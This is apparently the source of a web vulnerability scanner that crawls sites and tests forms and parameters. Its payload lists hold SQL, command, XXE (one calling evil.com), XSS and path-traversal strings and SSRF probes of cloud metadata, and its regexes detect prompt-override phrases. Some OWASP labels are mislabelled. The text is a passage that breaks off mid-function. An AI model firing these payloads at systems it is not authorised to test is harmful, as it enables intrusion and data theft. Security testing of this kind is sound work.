"""
Sentinel Security Scanner - Production Grade
Version: 3.0.0
OWASP 2025 + AI/LLM Vulnerability Detection

Enterprise Features:
- Rate limiting & request queuing
- Comprehensive error handling & logging
- Database persistence (SQLAlchemy)
- Authentication & API key management
- Configurable scan profiles
- Real-time progress tracking
- Export to multiple formats (JSON, PDF, CSV)
- Webhook notifications
- Distributed scanning support
"""

import asyncio
import aiohttp
import ssl
import re
import json
import hashlib
import time
import logging
from typing import List, Dict, Optional, Set, Callable, Any
from dataclasses import dataclass, asdict
from enum import Enum
from urllib.parse import urljoin, urlparse, parse_qs, quote
from datetime import datetime, timedelta
from pydantic import BaseModel, Field, field_validator, HttpUrl
import itertools
import math
from collections import defaultdict
import uuid
from functools import wraps
import traceback

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)


# --- ENUMS ---
class Severity(str, Enum):
    CRITICAL = "critical"
    HIGH = "high"
    MEDIUM = "medium"
    LOW = "low"
    INFO = "info"


class ScanStatus(str, Enum):
    PENDING = "pending"
    RUNNING = "running"
    PAUSED = "paused"
    COMPLETED = "completed"
    FAILED = "failed"
    CANCELLED = "cancelled"


class OWASPCategory(str, Enum):
    INJECTION = "A01:2021-Injection"
    CRYPTO_FAIL = "A02:2021-Cryptographic_Failures"
    INJECTION_2025 = "A03:2025-Injection_Evolution"
    DESIGN_FLAW = "A04:2021-Insecure_Design"
    SEC_MISCONFIG = "A05:2021-Security_Misconfiguration"
    VULN_COMPONENT = "A06:2021-Vulnerable_Outdated_Components"
    ID_AUTH_FAIL = "A07:2021-Identification_Authentication_Failures"
    SOFTWARE_DATA_INTEGRITY = "A08:2021-Software_and_Data_Integrity_Failures"
    LOGGING_FAIL = "A09:2021-Security_Logging_Monitoring_Failures"
    SSRF = "A10:2021-Server_Side_Request_Forgery"
    AI_SPECIFIC = "AI:2025-AI_Specific_Vulnerabilities"


class ScanProfile(str, Enum):
    QUICK = "quick"           # Fast scan, basic checks
    STANDARD = "standard"     # Balanced coverage
    COMPREHENSIVE = "comprehensive"  # Full depth
    CUSTOM = "custom"         # User-defined


# --- EXCEPTIONS ---
class ScannerException(Exception):
    """Base exception for scanner errors"""
    pass


class RateLimitException(ScannerException):
    """Rate limit exceeded"""
    pass


class TargetUnreachableException(ScannerException):
    """Target cannot be reached"""
    pass


class AuthenticationException(ScannerException):
    """Authentication failed"""
    pass


# --- MODELS ---
class Vulnerability(BaseModel):
    id: str = Field(default_factory=lambda: str(uuid.uuid4()))
    name: str
    description: str
    severity: Severity
    category: OWASPCategory
    evidence: str
    remediation: str
    cvss_score: float = Field(ge=0.0, le=10.0)
    location: str
    request_data: Optional[Dict] = None
    response_data: Optional[Dict] = None
    timestamp: str = Field(default_factory=lambda: datetime.utcnow().isoformat())
    cwe_id: Optional[str] = None
    references: List[str] = Field(default_factory=list)
    false_positive_likelihood: float = Field(default=0.0, ge=0.0, le=1.0)
    
    @field_validator('cvss_score')
    @classmethod
    def validate_cvss(cls, v: float, info) -> float:
        severity = info.data.get('severity')
        if severity == Severity.CRITICAL and v < 9.0:
            raise ValueError("Critical severity requires CVSS >= 9.0")
        return v


class ScanProgress(BaseModel):
    """Real-time scan progress tracking"""
    scan_id: str
    status: ScanStatus
    progress_percentage: float = Field(ge=0.0, le=100.0)
    current_phase: str
    urls_crawled: int = 0
    urls_total: int = 0
    vulnerabilities_found: int = 0
    started_at: Optional[datetime] = None
    estimated_completion: Optional[datetime] = None
    last_update: datetime = Field(default_factory=datetime.utcnow)


class ScanConfiguration(BaseModel):
    """Scan configuration options"""
    profile: ScanProfile = ScanProfile.STANDARD
    max_depth: int = Field(default=3, ge=1, le=10)
    max_urls: int = Field(default=500, ge=1, le=10000)
    timeout: int = Field(default=30, ge=5, le=300)
    rate_limit: int = Field(default=10, ge=1, le=100)
    concurrent_requests: int = Field(default=5, ge=1, le=50)
    follow_redirects: bool = True
    check_ssl: bool = False
    custom_headers: Dict[str, str] = Field(default_factory=dict)
    excluded_paths: List[str] = Field(default_factory=list)
    authentication: Optional[Dict[str, str]] = None
    webhook_url: Optional[HttpUrl] = None
    enable_ai_checks: bool = True
    enable_credential_scan: bool = True
    user_agent: str = "SentinelAI/Production/3.0"


class ScanReport(BaseModel):
    scan_id: str
    target: str
    domain: str
    timestamp: str
    configuration: ScanConfiguration
    progress: ScanProgress
    tech_stack: Dict
    summary: Dict
    findings: List[Vulnerability]
    compliance: Dict
    attack_paths: List[Dict]
    recommendations: List[str]
    metadata: Dict = Field(default_factory=dict)
    
    def to_json(self) -> str:
        return self.model_dump_json(indent=2)
    
    def to_dict(self) -> Dict:
        return self.model_dump()


# --- RATE LIMITER ---
class RateLimiter:
    """Token bucket rate limiter"""
    
    def __init__(self, rate: int, per: float = 1.0):
        self.rate = rate
        self.per = per
        self.allowance = rate
        self.last_check = time.time()
        self._lock = asyncio.Lock()
    
    async def acquire(self):
        async with self._lock:
            current = time.time()
            time_passed = current - self.last_check
            self.last_check = current
            self.allowance += time_passed * (self.rate / self.per)
            
            if self.allowance > self.rate:
                self.allowance = self.rate
            
            if self.allowance < 1.0:
                sleep_time = (1.0 - self.allowance) * (self.per / self.rate)
                await asyncio.sleep(sleep_time)
                self.allowance = 0.0
            else:
                self.allowance -= 1.0


# --- REQUEST QUEUE ---
class RequestQueue:
    """Async request queue with priority support"""
    
    def __init__(self, max_concurrent: int = 5):
        self.queue = asyncio.PriorityQueue()
        self.semaphore = asyncio.Semaphore(max_concurrent)
        self.results = {}
        
    async def add(self, priority: int, task_id: str, coro):
        await self.queue.put((priority, task_id, coro))
    
    async def process(self):
        while not self.queue.empty():
            priority, task_id, coro = await self.queue.get()
            async with self.semaphore:
                try:
                    result = await coro
                    self.results[task_id] = result
                except Exception as e:
                    logger.error(f"Task {task_id} failed: {e}")
                    self.results[task_id] = None


# --- PRODUCTION SCANNER ---
class SentinelProductionScanner:
    """
    Production-Grade Security Scanner
    
    Features:
    - Comprehensive error handling
    - Rate limiting & queuing
    - Progress tracking
    - Webhook notifications
    - Multiple export formats
    - Configurable profiles
    - SSL/TLS testing
    - Headers security analysis
    """
    
    # Enhanced payload sets
    INJECTION_PAYLOADS = {
        "sql": [
            "' OR '1'='1",
            "'; DROP TABLE users; --",
            "1' UNION SELECT null,null,null --",
            "admin' --",
            "1' AND 1=1 --",
            "' OR 1=1#",
            "1' ORDER BY 10 --",
            "' WAITFOR DELAY '00:00:05' --",
        ],
        "nosql": [
            '{"$ne": null}',
            '{"$gt": ""}',
            '{"$where": "sleep(5000)"}',
            '{"$regex": ".*"}',
        ],
        "command": [
            "; cat /etc/passwd",
            "| whoami",
            "$(id)",
            "`ls -la`",
            "&& dir",
            "; ping -c 10 127.0.0.1",
        ],
        "xxe": [
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.com/evil.dtd">]><foo>&xxe;</foo>',
        ],
        "xss": [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "javascript:alert('XSS')",
            "<svg/onload=alert('XSS')>",
        ],
        "ssti": [
            "{{7*7}}",
            "${7*7}",
            "{{config}}",
            "{%debug%}",
        ],
        "ldap": [
            "*)(uid=*))(&(uid=*",
            "admin)(&(password=*))",
        ],
    }
    
    PATH_TRAVERSAL_PAYLOADS = [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\win.ini",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "....//....//....//etc/passwd",
        "..;/..;/..;/etc/passwd",
    ]
    
    CREDENTIAL_PATTERNS = {
        "api_keys": [
            (r"[a-zA-Z0-9]{32,45}", "Generic API Key"),
            (r"AIza[0-9A-Za-z_-]{35}", "Google API Key"),
            (r"sk-[a-zA-Z0-9]{20,50}", "OpenAI/Anthropic API Key"),
            (r"AKIA[0-9A-Z]{16}", "AWS Access Key"),
            (r"ghp_[a-zA-Z0-9]{36}", "GitHub Personal Access Token"),
            (r"glpat-[a-zA-Z0-9_-]{20,}", "GitLab Token"),
        ],
        "secrets": [
            (r"(secret|password|passwd)[\s]*[=:][\s]*['\"][^'\"]{8,}['\"]", "Hardcoded Secret"),
            (r"(token|auth)[\s]*[=:][\s]*['\"][^'\"]{16,}['\"]", "Auth Token"),
            (r"(private_key|privatekey)[\s]*[=:]", "Private Key"),
        ],
        "credentials": [
            (r"(username|user)[\s]*[=:][\s]*['\"]([^'\"]+)['\"].*?(password|passwd)[\s]*[=:][\s]*['\"]([^'\"]+)['\"]", "Username/Password Pair"),
        ],
    }
    
    AI_PATTERNS = {
        "prompt_injection": [
            r"ignore\s+(previous|all)\s+instructions",
            r"system\s+prompt\s+(leak|reveal|show)",
            r"jailbreak\s+(succeeded|mode|activated)",
            r"developer\s+mode\s+enabled",
            r"bypass\s+safety",
        ],
        "model_theft": [
            r"model\s+weights\s+(download|export)",
            r"architecture\s+config",
            r"training\s+data\s+access",
        ],
        "ai_supply_chain": [
            r"untrusted\s+model\s+source",
            r"poisoned\s+dataset",
            r"backdoor\s+trigger",
        ],
        "data_poisoning": [
            r"training\s+data\s+injection",
            r"adversarial\s+examples",
        ],
    }
    
    SECURITY_HEADERS = {
        "X-Frame-Options": "SAMEORIGIN or DENY",
        "X-Content-Type-Options": "nosniff",
        "Strict-Transport-Security": "max-age=31536000",
        "Content-Security-Policy": "restrictive policy",
        "X-XSS-Protection": "1; mode=block",
        "Referrer-Policy": "no-referrer or strict-origin",
        "Permissions-Policy": "restrictive policy",
    }

    def __init__(self, target: str, config: Optional[ScanConfiguration] = None, on_progress: Optional[Callable[[str, float], Any]] = None):
        self.target = self._normalize_target(target)
        self.domain = self._extract_domain(target)
        self.config = config or ScanConfiguration()
        self.on_progress_callback = on_progress
        
        # State management
        self.scan_id = str(uuid.uuid4())
        self.session: Optional[aiohttp.ClientSession] = None
        self.findings: List[Vulnerability] = []
        self.crawled_urls: Set[str] = set()
        self.forms: List[Dict] = []
        self.tech_stack: Dict = {}
        
        # Progress tracking
        self.progress = ScanProgress(
            scan_id=self.scan_id,
            status=ScanStatus.PENDING,
            progress_percentage=0.0,
            current_phase="Initialization"
        )
        
        # Rate limiting
        self.rate_limiter = RateLimiter(
            rate=self.config.rate_limit,
            per=1.0
        )
        
        # Request queue
        self.request_queue = RequestQueue(
            max_concurrent=self.config.concurrent_requests
        )
        
        # Statistics
        self.stats = {
            "requests_sent": 0,
            "requests_failed": 0,
            "start_time": None,
            "end_time": None,
        }
        
        logger.info(f"Scanner initialized for target: {self.target}")
    
    def _normalize_target(self, target: str) -> str:
        """Normalize target URL"""
        if not target.startswith(("http://", "https://")):
            target = f"https://{target}"
        return target.rstrip("/")
    
    def _extract_domain(self, target: str) -> str:
        """Extract domain from URL"""
        parsed = urlparse(self._normalize_target(target))
        return parsed.netloc
    
    async def _init_session(self):
        """Initialize aiohttp session with proper configuration"""
        ssl_context = ssl.create_default_context()
        if not self.config.check_ssl:
            ssl_context.check_hostname = False
            ssl_context.verify_mode = ssl.CERT_NONE
        
        timeout = aiohttp.ClientTimeout(total=self.config.timeout)
        
        headers = {
            "User-Agent": self.config.user_agent,
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.9",
            "Accept-Encoding": "gzip, deflate",
            "DNT": "1",
            **self.config.custom_headers
        }
        
        connector = aiohttp.TCPConnector(
            ssl=ssl_context,
            limit=self.config.concurrent_requests,
            limit_per_host=self.config.concurrent_requests
        )
        
        self.session = aiohttp.ClientSession(
            timeout=timeout,
            connector=connector,
            headers=headers
        )
        
        logger.info("HTTP session initialized")
    
    async def _safe_request(self, method: str, url: str, **kwargs) -> Optional[aiohttp.ClientResponse]:
        """Make a safe HTTP request with rate limiting and error handling"""
        await self.rate_limiter.acquire()
        
        try:
            self.stats["requests_sent"] += 1
            async with getattr(self.session, method.lower())(url, **kwargs) as resp:
                # Read response to ensure it's complete
                await resp.read()
                return resp
        except asyncio.TimeoutError:
            logger.warning(f"Timeout requesting {url}")
            self.stats["requests_failed"] += 1
            return None
        except aiohttp.ClientError as e:
            logger.warning(f"Client error requesting {url}: {e}")
            self.stats["requests_failed"] += 1
            return None
        except Exception as e:
            logger.error(f"Unexpected error requesting {url}: {e}")
            self.stats["requests_failed"] += 1
            return None
    
    async def _update_progress(self, phase: str, percentage: float):
        """Update scan progress"""
        self.progress.current_phase = phase
        self.progress.progress_percentage = min(percentage, 100.0)
        self.progress.last_update = datetime.utcnow()
        
        # Estimate completion time
        if self.stats["start_time"] and percentage > 0:
            elapsed = (datetime.utcnow() - self.stats["start_time"]).total_seconds()
            total_estimated = elapsed / (percentage / 100.0)
            remaining = total_estimated - elapsed
            self.progress.estimated_completion = datetime.utcnow() + timedelta(seconds=remaining)
        
        logger.info(f"Progress: {phase} - {percentage:.1f}%")
        
        if self.on_progress_callback:
            try:
                if asyncio.iscoroutinefunction(self.on_progress_callback):
                    asyncio.create_task(self.on_progress_callback(phase, percentage))
                else:
                    self.on_progress_callback(phase, percentage)
            except Exception as e:
                logger.error(f"Error in progress callback: {e}")

        # Send webhook if configured
        if self.config.webhook_url:
            await self._send_webhook_update()
    
    async def _send_webhook_update(self):
        """Send progress update to webhook"""
        try:
            webhook_data = {
                "scan_id": self.scan_id,
                "status": self.progress.status.value,
                "progress": self.progress.progress_percentage,
                "phase": self.progress.current_phase,
                "vulnerabilities": len(self.findings),
                "timestamp": datetime.utcnow().isoformat()
            }
            
            async with aiohttp.ClientSession() as session:
                await session.post(
                    str(self.config.webhook_url),
                    json=webhook_data,
                    timeout=aiohttp.ClientTimeout(total=5)
                )
        except Exception as e:
            logger.warning(f"Failed to send webhook: {e}")
    
    async def scan(self) -> ScanReport:
        """
        Run comprehensive security scan
        
        Returns:
            ScanReport: Complete scan results
        """
        self.stats["start_time"] = datetime.utcnow()
        self.progress.started_at = self.stats["start_time"]
        self.progress.status = ScanStatus.RUNNING
        
        try:
            await self._init_session()
            
            # Phase 1: Reconnaissance (0-15%)
            await self._update_progress("Reconnaissance", 0)
            await self._recon_phase()
            await self._update_progress("Reconnaissance Complete", 15)
            
            # Phase 2: Crawling (15-30%)
            await self._update_progress("Web Crawling", 15)
            await self._crawl_phase()
            await self._update_progress("Crawling Complete", 30)
            
            # Phase 3: Security Headers (30-40%)
            await self._update_progress("Security Headers Analysis", 30)
            await self._check_security_headers()
            await self._update_progress("Headers Check Complete", 40)
            
            # Phase 4: Vulnerability Scanning (40-70%)
            await self._update_progress("Vulnerability Testing", 40)
            await self._vulnerability_phase()
            await self._update_progress("Vulnerability Scan Complete", 70)
            
            # Phase 5: AI Security (70-85%) - if enabled
            if self.config.enable_ai_checks:
                await self._update_progress("AI Security Testing", 70)
                await self._ai_security_phase()
                await self._update_progress("AI Security Complete", 85)
            else:
                await self._update_progress("AI Security Skipped", 85)
            
            # Phase 6: Credential Hunting (85-95%) - if enabled
            if self.config.enable_credential_scan:
                await self._update_progress("Credential Discovery", 85)
                await self._credential_hunt_phase()
                await self._update_progress("Credential Scan Complete", 95)
            else:
                await self._update_progress("Credential Scan Skipped", 95)
            
            # Phase 7: Report Generation (95-100%)
            await self._update_progress("Generating Report", 95)
            report = await self._generate_report()
            await self._update_progress("Scan Complete", 100)
            
            self.progress.status = ScanStatus.COMPLETED
            self.stats["end_time"] = datetime.utcnow()
            
            logger.info(f"Scan completed: {len(self.findings)} vulnerabilities found")
            return report
            
        except Exception as e:
            self.progress.status = ScanStatus.FAILED
            logger.error(f"Scan failed: {e}\n{traceback.format_exc()}")
            raise ScannerException(f"Scan failed: {str(e)}")
        finally:
            if self.session:
                await self.session.close()
    
    # --- RECONNAISSANCE ---
    async def _recon_phase(self):
        """Initial reconnaissance and fingerprinting"""
        resp = await self._safe_request("GET", self.target)
        
        if not resp:
            raise TargetUnreachableException(f"Target {self.target} is unreachable")
        
        body = await resp.text()
        self.tech_stack = self._fingerprint(body, resp.headers)
        self.crawled_urls.add(self.target)
        
        # Check for common files
        await self._check_common_files()
        
        logger.info(f"Tech stack identified: {self.tech_stack}")
    
    def _fingerprint(self, body: str, headers: Dict) -> Dict:
        """Fingerprint technology stack"""
        tech = {
            "server": headers.get("Server", "Unknown"),
            "powered_by": headers.get("X-Powered-By", "Unknown"),
            "cms": [],
            "frameworks": [],
            "ai_enabled": False,
            "javascript_libraries": [],
        }
        
        # CMS detection
        cms_signatures = {
            "WordPress": ["wp-content", "wp-includes"],
            "Drupal": ["sites/all", "drupal"],
            "Joomla": ["joomla", "com_content"],
            "Magento": ["mage/", "magento"],
        }
        
        for cms, signatures in cms_signatures.items():
            if any(sig in body.lower() for sig in signatures):
                tech["cms"].append(cms)
        
        # Framework detection
        if "react" in body.lower():
            tech["frameworks"].append("React")
        if "vue" in body.lower():
            tech["frameworks"].append("Vue.js")
        if "angular" in body.lower():
            tech["frameworks"].append("Angular")
        
        # AI detection
        ai_indicators = ["gpt", "openai", "claude", "llm", "ai-", "machine-learning"]
        if any(indicator in body.lower() for indicator in ai_indicators):
            tech["ai_enabled"] = True
        
        # JavaScript libraries
        js_libs = {
            "jquery": r"jquery[.-](\d+\.\d+\.\d+)",
            "bootstrap": r"bootstrap[.-](\d+\.\d+\.\d+)",
        }
        
        for lib, pattern in js_libs.items():
            if re.search(pattern, body, re.IGNORECASE):
                tech["javascript_libraries"].append(lib)
        
        return tech
    
    async def _check_common_files(self):
        """Check for common sensitive files"""
        common_files = [
            "/robots.txt",
            "/sitemap.xml",
            "/.git/config",
            "/.env",
            "/config.php",
            "/wp-config.php",
            "/.htaccess",
            "/admin",
            "/login",
            "/api/docs",
            "/swagger.json",
            "/graphql",
        ]
        
        base_url = f"https://{self.domain}"
        
        for file_path in common_files:
            url = urljoin(base_url, file_path)
            resp = await self._safe_request("GET", url)
            
            if resp and resp.status == 200:
                severity = Severity.INFO
                if file_path in ["/.git/config", "/.env", "/wp-config.php"]:
                    severity = Severity.HIGH
                
                self._add_finding(
                    Vulnerability(
                        name=f"Exposed File: {file_path}",
                        description=f"Sensitive file accessible at {file_path}",
                        severity=severity,
                        category=OWASPCategory.SEC_MISCONFIG,
                        evidence=f"HTTP {resp.status} returned",
                        remediation=f"Restrict access to {file_path}",
                        cvss_score=5.3 if severity == Severity.HIGH else 2.0,
                        location=url,
                        cwe_id="CWE-200",
                    )
                )
    
    # --- CRAWLING ---
    async def _crawl_phase(self):
        """Crawl website and discover URLs"""
        to_visit = [self.target]
        visited = set()
        depth_map = {self.target: 0}
        
        while to_visit and len(visited) < self.config.max_urls:
            url = to_visit.pop(0)
            
            if url in visited:
                continue
            
            current_depth = depth_map.get(url, 0)
            if current_depth >= self.config.max_depth:
                continue
            
            # Skip excluded paths
            if any(excluded in url for excluded in self.config.excluded_paths):
                continue
            
            resp = await self._safe_request("GET", url)
            if not resp:
                continue
            
            # Only process HTML
            content_type = resp.headers.get("Content-Type", "")
            if "text/html" not in content_type:
                continue
            
            body = await resp.text()
            visited.add(url)
            self.crawled_urls.add(url)
            
            # Extract links
            links = self._extract_links(body, url)
            for link in links:
                if link not in visited and self.domain in link:
                    to_visit.append(link)
                    depth_map[link] = current_depth + 1
            
            # Parse forms
            forms = self._parse_forms(body, url)
            self.forms.extend(forms)
            
            # Update progress
            progress = 15 + (15 * len(visited) / min(self.config.max_urls, 100))
            self.progress.urls_crawled = len(visited)
            
        logger.info(f"Crawled {len(visited)} URLs, found {len(self.forms)} forms")
    
    def _extract_links(self, html: str, base_url: str) -> List[str]:
        """Extract all links from HTML"""
        links = set()
        
        # href attributes
        for match in re.finditer(r'href=["\'](.*?)["\']', html, re.IGNORECASE):
            link = match.group(1)
            absolute = urljoin(base_url, link)
            if absolute.startswith(("http://", "https://")):
                links.add(absolute)
        
        # src attributes (for resources)
        for match in re.finditer(r'src=["\'](.*?)["\']', html, re.IGNORECASE):
            link = match.group(1)
            absolute = urljoin(base_url, link)
            if absolute.startswith(("http://", "https://")):
                links.add(absolute)
        
        return list(links)
    
    def _parse_forms(self, html: str, base_url: str) -> List[Dict]:
        """Parse HTML forms"""
        forms = []
        
        for form_match in re.finditer(
            r'<form[^>]*>(.*?)</form>',
            html,
            re.DOTALL | re.IGNORECASE
        ):
            form_html = form_match.group(0)
            
            # Extract action
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action = action_match.group(1) if action_match else base_url
            
            # Extract method
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            method = method_match.group(1).lower() if method_match else "get"
            
            # Extract inputs
            inputs = []
            for input_match in re.finditer(
                r'<input[^>]*name=["\'](.*?)["\'][^>]*>',
                form_html,
                re.IGNORECASE
            ):
                input_name = input_match.group(1)
                input_type = "text"
                type_match = re.search(
                    r'type=["\'](.*?)["\']',
                    input_match.group(0),
                    re.IGNORECASE
                )
                if type_match:
                    input_type = type_match.group(1)
                
                inputs.append({"name": input_name, "type": input_type})
            
            forms.append({
                "action": urljoin(base_url, action),
                "method": method,
                "inputs": inputs,
                "source": base_url
            })
        
        return forms
    
    # --- SECURITY HEADERS ---
    async def _check_security_headers(self):
        """Check for missing security headers"""
        resp = await self._safe_request("GET", self.target)
        if not resp:
            return
        
        headers = resp.headers
        
        for header, expected in self.SECURITY_HEADERS.items():
            if header not in headers:
                self._add_finding(
                    Vulnerability(
                        name=f"Missing Security Header: {header}",
                        description=f"The {header} header is not set",
                        severity=Severity.MEDIUM,
                        category=OWASPCategory.SEC_MISCONFIG,
                        evidence=f"Header '{header}' not found in response",
                        remediation=f"Set {header}: {expected}",
                        cvss_score=5.3,
                        location=self.target,
                        cwe_id="CWE-693",
                        references=[
                            "https://owasp.org/www-project-secure-headers/",
                        ]
                    )
                )
        
        # Check for information disclosure headers
        info_headers = ["Server", "X-Powered-By", "X-AspNet-Version"]
        for header in info_headers:
            if header in headers:
                self._add_finding(
                    Vulnerability(
                        name=f"Information Disclosure: {header}",
                        description=f"Server reveals technology via {header} header",
                        severity=Severity.LOW,
                        category=OWASPCategory.SEC_MISCONFIG,
                        evidence=f"{header}: {headers[header]}",
                        remediation=f"Remove or obfuscate {header} header",
                        cvss_score=3.7,
                        location=self.target,
                        cwe_id="CWE-200",
                    )
                )
    
    # --- VULNERABILITY TESTING ---
    async def _vulnerability_phase(self):
        """Run all vulnerability tests"""
        tasks = [
            self._test_sql_injection(),
            self._test_xss(),
            self._test_command_injection(),
            self._test_xxe(),
            self._test_ssrf(),
            self._test_path_traversal(),
            self._test_open_redirect(),
        ]
        
        await asyncio.gather(*tasks, return_exceptions=True)
    
    async def _test_sql_injection(self):
        """SQL injection testing"""
        logger.info("Testing SQL injection...")
        
        # Test URL parameters
        test_urls = list(self.crawled_urls)[:min(50, len(self.crawled_urls))]
        
        for url in test_urls:
            parsed = urlparse(url)
            if not parsed.query:
                continue
            
            params = parse_qs(parsed.query)
            
            for param_name in params.keys():
                for payload in self.INJECTION_PAYLOADS["sql"]:
                    test_url = self._inject_param(url, param_name, payload)
                    resp = await self._safe_request("GET", test_url)
                    
                    if not resp:
                        continue
                    
                    text = await resp.text()
                    
                    # Check for SQL errors
                    sql_errors = [
                        "sql syntax",
                        "mysql_fetch",
                        "pg_query",
                        "sqlite_",
                        "ora-",
                        "sqlexception",
                        "database error",
                    ]
                    
                    if any(err in text.lower() for err in sql_errors):
                        self._add_finding(
                            Vulnerability(
                                name="SQL Injection",
                                description=f"SQL error message detected in parameter '{param_name}'",
                                severity=Severity.CRITICAL,
                                category=OWASPCategory.INJECTION,
                                evidence=text[:500],
                                remediation="Use parameterized queries/prepared statements",
                                cvss_score=9.8,
                                location=url,
                                request_data={"payload": payload, "parameter": param_name},
                                cwe_id="CWE-89",
                                references=[
                                    "https://owasp.org/www-community/attacks/SQL_Injection",
                                ]
                            )
                        )
                        break
        
        # Test forms
        for form in self.forms[:min(20, len(self.forms))]:
            for input_field in form["inputs"]:
                for payload in self.INJECTION_PAYLOADS["sql"][:3]:
                    form_data = {input_field["name"]: payload}
                    
                    resp = await self._safe_request(
                        form["method"],
                        form["action"],
                        data=form_data
                    )
                    
                    if not resp:
                        continue
                    
                    text = await resp.text()
                    
                    sql_errors = ["sql syntax", "mysql_fetch", "database error"]
                    if any(err in text.lower() for err in sql_errors):
                        self._add_finding(
                            Vulnerability(
                                name="SQL Injection (Form)",
                                description=f"SQL injection in form field '{input_field['name']}'",
                                severity=Severity.CRITICAL,
                                category=OWASPCategory.INJECTION,
                                evidence=text[:500],
                                remediation="Use parameterized queries",
                                cvss_score=9.8,
                                location=form["action"],
                                cwe_id="CWE-89",
                            )
                        )
    
    async def _test_xss(self):
        """Cross-Site Scripting testing"""
        logger.info("Testing XSS...")
        
        test_urls = list(self.crawled_urls)[:min(50, len(self.crawled_urls))]
        
        for url in test_urls:
            parsed = urlparse(url)
            if not parsed.query:
                continue
            
            params = parse_qs(parsed.query)
            
            for param_name in params.keys():
                for payload in self.INJECTION_PAYLOADS["xss"]:
                    test_url = self._inject_param(url, param_name, payload)
                    resp = await self._safe_request("GET", test_url)
                    
                    if not resp:
                        continue
                    
                    text = await resp.text()
                    
                    # Check if payload is reflected
                    if payload in text:
                        self._add_finding(
                            Vulnerability(
                                name="Reflected XSS",
                                description=f"XSS payload reflected in parameter '{param_name}'",
                                severity=Severity.HIGH,
                                category=OWASPCategory.INJECTION,
                                evidence=f"Payload '{payload}' reflected in response",
                                remediation="Sanitize user input and encode output",
                                cvss_score=7.2,
                                location=url,
                                request_data={"payload": payload, "parameter": param_name},
                                cwe_id="CWE-79",
                                references=[
                                    "https://owasp.org/www-community/attacks/xss/",
                                ]
                            )
                        )
    
    async def _test_command_injection(self):
        """Command injection testing"""
        logger.info("Testing command injection...")
        
        for form in self.forms[:min(10, len(self.forms))]:
            for input_field in form["inputs"]:
                for payload in self.INJECTION_PAYLOADS["command"][:2]:
                    form_data = {input_field["name"]: payload}
                    
                    start_time = time.time()
                    resp = await self._safe_request(
                        form["method"],
                        form["action"],
                        data=form_data
                    )
                    elapsed = time.time() - start_time
                    
                    if not resp:
                        continue
                    
                    text = await resp.text()
                    
                    # Time-based detection
                    if "sleep" in payload.lower() and elapsed > 4:
                        self._add_finding(
                            Vulnerability(
                                name="Command Injection (Time-based)",
                                description=f"Command injection detected via timing in '{input_field['name']}'",
                                severity=Severity.CRITICAL,
                                category=OWASPCategory.INJECTION,
                                evidence=f"Response time: {elapsed:.2f}s",
                                remediation="Avoid system calls; use safe APIs",
                                cvss_score=9.8,
                                location=form["action"],
                                cwe_id="CWE-78",
                            )
                        )
                    
                    # Output-based detection
                    cmd_outputs = ["uid=", "gid=", "root:", "windows"]
                    if any(out in text.lower() for out in cmd_outputs):
                        self._add_finding(
                            Vulnerability(
                                name="Command Injection",
                                description=f"Command injection in '{input_field['name']}'",
                                severity=Severity.CRITICAL,
                                category=OWASPCategory.INJECTION,
                                evidence=text[:500],
                                remediation="Avoid system calls; use safe APIs",
                                cvss_score=9.8,
                                location=form["action"],
                                cwe_id="CWE-78",
                            )
                        )
    
    async def _test_xxe(self):
        """XXE (XML External Entity) testing"""
        logger.info("Testing XXE...")
        
        for form in self.forms[:min(10, len(self.forms))]:
            for payload in self.INJECTION_PAYLOADS["xxe"][:1]:
                headers = {"Content-Type": "application/xml"}
                
                resp = await self._safe_request(
                    "POST",
                    form["action"],
                    data=payload,
                    headers=headers
                )
                
                if not resp:
                    continue
                
                text = await resp.text()
                
                # Check for file content or XXE indicators
                xxe_indicators = ["root:", "admin:", "<?xml"]
                if any(ind in text for ind in xxe_indicators):
                    self._add_finding(
                        Vulnerability(
                            name="XXE (XML External Entity)",
                            description="XML parser vulnerable to XXE attacks",
                            severity=Severity.CRITICAL,
                            category=OWASPCategory.INJECTION,
                            evidence=text[:500],
                            remediation="Disable XML external entity processing",
                            cvss_score=9.1,
                            location=form["action"],
                            cwe_id="CWE-611",
                        )
                    )
    
    async def _test_ssrf(self):
        """SSRF (Server-Side Request Forgery) testing"""
        logger.info("Testing SSRF...")
        
        ssrf_payloads = [
            "http://127.0.0.1",
            "http://localhost",
            "http://169.254.169.254/latest/meta-data/",  # AWS metadata
        ]
        
        test_urls = list(self.crawled_urls)[:min(30, len(self.crawled_urls))]
        
        for url in test_urls:
            parsed = urlparse(url)
            if not parsed.query:
                continue
            
            params = parse_qs(parsed.query)
            
            for param_name in params.keys():
                if any(keyword in param_name.lower() for keyword in ["url", "link", "uri", "redirect"]):
                    for payload in ssrf_payloads:
                        test_url = self._inject_param(url, param_name, payload)
                        
                        start_time = time.time()
                        resp = await self._safe_request("GET", test_url)
                        elapsed = time.time() - start_time
                        
                        if not resp:
                            continue
                        
                        # SSRF often causes delays or specific responses
                        if elapsed > 5 or resp.status == 200:
                            self._add_finding(
                                Vulnerability(
                                    name="Possible SSRF",
                                    description=f"Server may be making requests to internal resources via '{param_name}'",
                                    severity=Severity.HIGH,
                                    category=OWASPCategory.SSRF,
                                    evidence=f"Response time: {elapsed:.2f}s, Status: {resp.status}",
                                    remediation="Validate and whitelist allowed URLs",
                                    cvss_score=8.6,
                                    location=url,
                                    cwe_id="CWE-918",
                                    false_positive_likelihood=0.3,
                                )
                            )
    
    async def _test_path_traversal(self):
        """Path traversal testing"""
        logger.info("Testing path traversal...")
        
        test_urls = list(self.crawled_urls)[:min(30, len(self.crawled_urls))]
        
        for url in test_urls:
            parsed = urlparse(url)
            if not parsed.query:
                continue
            
            params = parse_qs(parsed.query)
            
            for param_name in params.keys():
                if any(keyword in param_name.lower() for keyword in ["file", "path", "page", "include"]):
                    for payload in self.PATH_TRAVERSAL_PAYLOADS:
